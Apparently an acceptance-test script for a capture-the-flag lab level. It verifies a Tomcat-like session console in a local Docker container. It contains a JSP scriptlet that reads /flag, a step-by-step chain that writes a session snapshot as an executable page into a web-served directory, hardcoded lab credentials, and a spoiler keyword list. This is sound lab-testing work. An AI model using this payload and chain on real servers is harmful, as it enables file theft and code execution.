#!/usr/bin/env bash
# 第 22 关验收：正常业务 / 负对照 / 预期链（会话快照写入 Web 可达目录）/ 隔离 / 无剧透 / 重置后复测 / 清理
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$HERE/../../../..//infra/lib.sh"
lab_begin "$HERE" 18222

CJ="$TMP/cookies.txt"
auth() { curl -sS -b "$CJ" -c "$CJ" "$@"; }
code() { curl -sS -o /dev/null -w '%{http_code}' "$@"; }
code_auth() { auth -o /dev/null -w '%{http_code}' "$@"; }
login() { auth -o /dev/null -w '%{http_code}' -d 'username=appdev&password=Anvil%402026' "$BASE/manager/html/login"; }
ctn() { docker ps -qf name=anvil-22 | head -1; }
ctn_run() { docker exec "$(ctn)" sh -c "$1"; }
wait_code_auth() {
  local url="$1" want="$2" i c
  for i in $(seq 1 60); do
    c=$(code_auth "$url" || true)
    if [ "$c" = "$want" ]; then printf '%s' "$c"; return 0; fi
    sleep 0.5
  done
  printf '%s' "$c"
}
wait_code() {
  local url="$1" want="$2" i c
  for i in $(seq 1 60); do
    c=$(code "$url" || true)
    if [ "$c" = "$want" ]; then printf '%s' "$c"; return 0; fi
    sleep 0.5
  done
  printf '%s' "$c"
}
policy() {
  auth -o /dev/null -w '%{http_code}' --data-urlencode "pathname=${1-}" \
    --data "reloadable=${2-}" --data-urlencode "appBase=${3-}" "$BASE/manager/html/policy"
}
extx() {
  auth -o /dev/null -w '%{http_code}' -F "extFile=@$1;filename=$2" "$BASE/manager/html/ext"
}

# 会话备注里的页面片段：被当作 JSP 编译时读取容器内的目标文件
cat > "$TMP/diag.txt" <<'JSP'
<% String f = new String(java.nio.file.Files.readAllBytes(java.nio.file.Paths.get("/flag")), "UTF-8"); out.print("LEAK[" + f.trim() + "]"); %>
JSP
printf 'not a zip archive\n' > "$TMP/probe.jar"
printf 'plain text connector\n' > "$TMP/probe.txt"

echo "== 第 22 关 · Anvil Ops 会话与刷新 =="
lab_down; lab_up; lab_wait /healthz 120 0.5

printf '\n[1] 正常业务\n'
assert_eq "$(code "$BASE/manager/html")" "302" "未登录访问控制台跳转登录页"
assert_contains "$(curl -sS "$BASE/manager/html/login")" "会话与刷新" "登录页渲染控制台标题"
assert_eq "$(code -d 'username=appdev&password=wrong' "$BASE/manager/html/login")" "401" "错误口令被拒绝"
assert_eq "$(login)" "302" "账号登录成功并跳转控制台"
console=$(auth "$BASE/manager/html")
assert_contains "$console" "会话" "控制台渲染会话表"
assert_contains "$console" "刷新策略" "控制台渲染刷新策略分区"
assert_contains "$console" "SESSIONS.ser" "控制台显示默认快照文件名"
assert_contains "$console" "webapps" "控制台显示默认应用目录"
assert_contains "$console" "许澄" "会话表列当前登录用户"
assert_eq "$(code -b "$CJ" "$BASE/manager/css/manager.css")" "200" "控制台样式表可加载"
assert_contains "$(auth "$BASE/manager/html/session")" "编号" "会话详情渲染会话编号"
assert_contains "$(auth "$BASE/manager/html/status")" "快照目录" "服务状态显示快照目录"
assert_contains "$(auth "$BASE/manager/html/help")" "刷新应用" "刷新说明页渲染业务说明"
assert_eq "$(curl -sS "$BASE/healthz")" "ok" "健康检查返回 ok"

sid_before=$(auth "$BASE/manager/html/session" | grep -o '编号</small></td><td class="row-left"><small>[0-9A-F]*' | grep -o '[0-9A-F]*$')
assert_eq "$(auth -o /dev/null -w '%{http_code}' --data-urlencode diag@"$TMP/diag.txt" "$BASE/manager/html/session")" "302" "诊断备注保存后回跳会话详情"
assert_contains "$(auth "$BASE/manager/html/session")" "&lt;%" "备注在页面上被转义显示"
assert_eq "$(auth -o /dev/null -w '%{http_code}' -X POST "$BASE/manager/html/reload")" "302" "手动刷新应用返回跳转"
assert_eq "$(wait_code_auth "$BASE/manager/html" 200)" "200" "刷新后控制台恢复 200"
sid_after=$(auth "$BASE/manager/html/session" | grep -o '编号</small></td><td class="row-left"><small>[0-9A-F]*' | grep -o '[0-9A-F]*$')
assert_eq "$sid_after" "$sid_before" "刷新后会话编号不变"
assert_contains "$(auth "$BASE/manager/html/session")" "LEAK" "刷新后会话备注仍在"
assert_eq "$(auth -o /dev/null -w '%{http_code}' "$BASE/manager/html/logout")" "302" "退出登录返回跳转"
assert_eq "$(code "$BASE/manager/html")" "302" "退出后控制台要求重新登录"

printf '\n[2] 负对照\n'
assert_eq "$(code -X POST -d 'pathname=/var/anvil/snapshots/x.jsp' "$BASE/manager/html/policy")" "401" "未登录改刷新策略被拒绝"
assert_eq "$(code "$BASE/manager/html/session")" "302" "未登录访问会话详情跳转登录页"
login >/dev/null
assert_eq "$(policy /etc/session.jsp on "")" "400" "快照文件写到快照目录之外被拒绝"
assert_contains "$(auth --data-urlencode "pathname=/etc/session.jsp" --data "reloadable=on" "$BASE/manager/html/policy")" "必须位于" "拒绝时说明快照目录限制"
assert_eq "$(policy "/var/anvil/snapshots/../x.jsp" on "")" "400" "快照文件名含上级目录被拒绝"
assert_eq "$(policy "/var/anvil/snapshots/session.jsp" on "/no/such/appbase")" "400" "不存在的应用目录被拒绝"
assert_eq "$(extx "$TMP/probe.txt" probe.txt)" "403" "非 jar 扩展包被拒绝"
assert_eq "$(ctn_run 'ls /usr/local/tomcat/webapps/ROOT/WEB-INF/lib | grep -c "^ext-"' || true)" "0" "被拒绝的扩展包没有落进 WEB-INF/lib"
assert_eq "$(policy "" on "")" "302" "关闭会话快照（快照文件名留空）"
auth -o /dev/null -X POST "$BASE/manager/html/reload"
wait_code "$BASE/manager/html" 200 >/dev/null
assert_eq "$(code -b "$CJ" "$BASE/manager/html")" "302" "未启用快照时刷新后会话不保留"
assert_eq "$(ctn_run 'ls /var/anvil/snapshots | grep -c "session.jsp"' || true)" "0" "未启用快照时刷新不写快照文件"

login >/dev/null
auth -o /dev/null --data-urlencode diag@"$TMP/diag.txt" "$BASE/manager/html/session"
assert_eq "$(policy "/var/anvil/snapshots/session.jsp" "" "")" "302" "只设置快照文件名（自动刷新仍关闭）"
assert_eq "$(extx "$TMP/probe.jar" probe.jar)" "302" "扩展包以 jar 后缀通过校验"
assert_eq "$(ctn_run 'ls /usr/local/tomcat/webapps/ROOT/WEB-INF/lib | grep -c "^ext-"' || true)" "1" "扩展包已落进 WEB-INF/lib"
sleep 20
assert_eq "$(code_auth "$BASE/manager/html")" "200" "自动刷新关闭时扩展包变化不触发刷新"
assert_eq "$(ctn_run 'ls /var/anvil/snapshots | grep -c "session.jsp"' || true)" "0" "自动刷新关闭时不产生快照文件"
assert_eq "$(code "$BASE/snapshots/session.jsp")" "404" "应用目录未指向快照目录时快照文件不可访问"

printf '\n[3] 预期利用\n'
assert_eq "$(policy "/var/anvil/snapshots/session.jsp" on "/var/anvil")" "302" "启用自动刷新并把应用目录指向快照目录的上级"
assert_eq "$(wait_code_auth "$BASE/manager/html" 404)" "404" "非法扩展包让应用刷新失败"
assert_eq "$(ctn_run 'test -s /var/anvil/snapshots/session.jsp && echo yes')" "yes" "刷新失败后会话快照留在快照目录"
curl -sS "$BASE/snapshots/session.jsp" -o "$TMP/leak.bin"
assert_eq "$(grep -a -c -- "$FLAG" "$TMP/leak.bin" || true)" "1" "快照文件按页面执行并返回目标内容"
assert_eq "$(ctn_run 'cat /flag')" "$FLAG" "返回内容与容器内目标文件逐字符一致"
assert_eq "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/snapshots/README.txt")" "200" "快照目录被当作应用部署并对外提供"

printf '\n[4] 隔离\n'
assert_eq "$(code "$BASE/flag")" "404" "目标文件不在 Web 根下"
assert_eq "$(code "$BASE/WEB-INF/web.xml")" "404" "部署描述不可直接下载"
assert_eq "$(ctn_run 'stat -c %a /flag')" "444" "目标文件只读挂载"
assert_eq "$(ctn_run 'stat -c %U /var/anvil/snapshots/session.jsp')" "root" "快照文件由容器进程写入"
assert_eq "$(code_auth "$BASE/manager/html")" "404" "应用刷新失败后控制台不可用"
assert_eq "$(code "$BASE/snapshots/session.jsp")" "200" "快照仍可访问"

printf '\n[5] 无剧透\n'
spoil='CVE-|CWE-|漏洞|绕过|bypass|webshell|payload|exploit|flag\{|提权|攻击链|内存马|反序列化'
auth "$BASE/manager/html/session" > "$TMP/page-session.html" 2>/dev/null || true
hits=$(grep -Eo "$spoil" "$TMP/page-session.html" | sort -u | tr '\n' ' ' || true)
if [ -z "$hits" ]; then ok "会话详情页无机制关键词"; else bad "会话详情页命中关键词：$hits"; fi
hits=$(grep -Eo 'CVE-|CWE-|漏洞|绕过|bypass|webshell|payload|exploit|提权|攻击链|内存马|反序列化' "$HERE/statement.md" | sort -u | tr '\n' ' ' || true)
if [ -z "$hits" ]; then ok "题面不含机制关键词"; else bad "题面命中关键词：$hits"; fi
hits=$(grep -Eo 'SESSIONS\.ser|appBase|WEB-INF|reloadable|/var/anvil' "$HERE/statement.md" | sort -u | tr '\n' ' ' || true)
if [ -z "$hits" ]; then ok "题面不含实现细节"; else bad "题面命中实现细节：$hits"; fi
if [ -f "$HERE/writeup.md" ]; then ok "WriteUp 存在"; else bad "WriteUp 缺失"; fi
if [ -f "$HERE/checks/solve.sh" ]; then ok "验收脚本存在"; else bad "验收脚本缺失"; fi

printf '\n[6] 重置后复测\n'
lab_reset
lab_wait /healthz 120 0.5
assert_eq "$(login)" "302" "重置后重新登录"
assert_eq "$(ctn_run 'ls /var/anvil/snapshots | grep -c "session.jsp"' || true)" "0" "重置后快照目录干净"
auth -o /dev/null --data-urlencode diag@"$TMP/diag.txt" "$BASE/manager/html/session"
assert_eq "$(policy "/var/anvil/snapshots/session.jsp" on "/var/anvil")" "302" "重置后重新设置刷新策略"
assert_eq "$(extx "$TMP/probe.jar" probe.jar)" "302" "重置后重新上传扩展包"
assert_eq "$(wait_code_auth "$BASE/manager/html" 404)" "404" "重置后刷新同样失败"
curl -sS "$BASE/snapshots/session.jsp" -o "$TMP/leak2.bin"
assert_eq "$(grep -a -c -- "$FLAG" "$TMP/leak2.bin" || true)" "1" "重置后仍能取回目标内容"

printf '\n[7] 清理\n'
lab_down
assert_eq "$(docker ps -a --format '{{.Names}}' | grep -c 'anvil-22' || true)" "0" "测试后容器已清理"
assert_eq "$(grep -c '127.0.0.1:' "$HERE/docker/docker-compose.yaml")" "1" "服务只绑定本机回环地址"
assert_eq "$(grep -c 'no-new-privileges' "$HERE/docker/docker-compose.yaml")" "1" "容器带 no-new-privileges"

lab_finish
